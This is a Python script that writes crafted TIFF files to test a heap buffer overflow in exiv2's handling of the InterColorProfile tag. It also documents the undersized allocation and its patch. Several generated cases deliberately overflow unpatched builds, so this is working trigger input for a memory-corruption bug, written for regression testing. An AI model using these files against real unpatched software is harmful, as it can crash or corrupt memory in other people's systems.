#!/usr/bin/env python3
"""Generate crafted big-endian TIFF files that probe TiffImage::readMetadata.

Usage: python3 icc_make_cases.py OUTDIR

Each file carries a TIFF IFD0 with one Exif.Image.InterColorProfile entry
(tag 0x8773) of a chosen TIFF type and element count.  The tag value is
`count` elements of the chosen type (count*typeSize bytes of data, written
at an offset when it does not fit inline).  The entry is the only payload,
so TiffImage::readMetadata always reaches the InterColorProfile branch
(src/tiffimage.cpp) when the tag is present.

The probed invariant is that the destination buffer iccProfile_ must hold
at least pos->count()*pos->typeSize() bytes before pos->copy() writes into
it, because ValueType<T>::copy writes typeSize bytes per element (value.hpp).
The unpatched allocation iccProfile_.alloc(pos->count()) reserves only
`count` bytes, so for any type with typeSize > 1 and count >= 1 the copy
overflows by count*(typeSize-1) bytes.  The patched allocation
iccProfile_.alloc(pos->count()*pos->typeSize()) reserves the full size.

The TIFF types and their typeSize (TypeInfo::typeSize, src/types.cpp):
  1 BYTE 1, 2 ASCII 1, 3 SHORT 2, 4 LONG 4, 5 RATIONAL 8, 6 SBYTE 1,
  7 UNDEFINED 1, 8 SSHORT 2, 9 SLONG 4, 10 SRATIONAL 8, 11 FLOAT 4,
  12 DOUBLE 8.

The manifest (OUTDIR/MANIFEST.tsv) lists each case name and its spec.  A
case file is named <case>.tif.  The companion runner feeds each to the
exiv2 summary print (the PoC path printSummary -> readMetadata), which is
the path poc4-d2Data takes.
"""
import struct
import sys
from pathlib import Path

T_INTERCOLOR = 0x8773

# TIFF type id -> (name, typeSize)
TYPES = {
    1:  ("byte", 1),
    2:  ("ascii", 1),
    3:  ("short", 2),
    4:  ("long", 4),
    5:  ("rational", 8),
    6:  ("sbyte", 1),
    7:  ("undefined", 1),
    8:  ("sshort", 2),
    9:  ("slong", 4),
    10: ("srational", 8),
    11: ("float", 4),
    12: ("double", 8),
}


def build_tiff(entries):
    """entries: list of (tag, typ, count). Returns big-endian TIFF bytes.

    Layout: header(8) | IFD0(n entries + next-ifd ptr) | ext data.
    The value of each entry is count*typeSize bytes of filler (0x11), inline
    when it fits in 4 bytes, else written to the ext area at an offset.
    """
    header = b"MM\x00\x2a" + struct.pack(">I", 8)
    ifd0_off = 8
    n = len(entries)
    ifd0_size = 2 + 12 * n + 4
    ext_base = ifd0_off + ifd0_size
    ext = b""

    ifd0 = struct.pack(">H", n)
    for tag, typ, count in entries:
        tsize = TYPES[typ][1]
        nbytes = count * tsize
        data = bytes([0x11]) * nbytes
        if nbytes <= 4:
            field = data + b"\x00" * (4 - nbytes)
            ifd0 += struct.pack(">HHI", tag, typ, count) + field
        else:
            off = ext_base + len(ext)
            ext += data
            ifd0 += struct.pack(">HHI", tag, typ, count) + struct.pack(">I", off)
    ifd0 += struct.pack(">I", 0)
    return header + ifd0 + ext


def cases():
    """Yield (name, description, entries)."""
    # No InterColorProfile tag: the branch is not entered.
    yield ("no_icc", "no InterColorProfile tag (findKey end, branch skipped)", [])

    for typ, (tname, tsize) in TYPES.items():
        # count 0: nothing is written, no overflow regardless of type
        yield (f"{tname}_c0", f"type {typ} ({tname}) typeSize {tsize}, count 0",
               [(T_INTERCOLOR, typ, 0)])
        # count 1
        yield (f"{tname}_c1", f"type {typ} ({tname}) typeSize {tsize}, count 1",
               [(T_INTERCOLOR, typ, 1)])
        # count 10 (the poc4-d2Data count)
        yield (f"{tname}_c10", f"type {typ} ({tname}) typeSize {tsize}, count 10",
               [(T_INTERCOLOR, typ, 10)])

    # the poc count on a safe type (byte) at a larger count: still safe
    yield ("byte_c100", "type 1 (byte) typeSize 1, count 100 (large but safe)",
           [(T_INTERCOLOR, 1, 100)])
    # a double at count 2: overflow lands on the second element (as poc4 does)
    yield ("double_c2", "type 12 (double) typeSize 8, count 2",
           [(T_INTERCOLOR, 12, 2)])


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    man = ["case\tdescription"]
    n = 0
    for name, desc, entries in cases():
        (outdir / f"{name}.tif").write_bytes(build_tiff(entries))
        man.append(f"{name}\t{desc}")
        n += 1
    (outdir / "MANIFEST.tsv").write_text("\n".join(man) + "\n")
    print(f"wrote {n} cases to {outdir}")


if __name__ == "__main__":
    main()
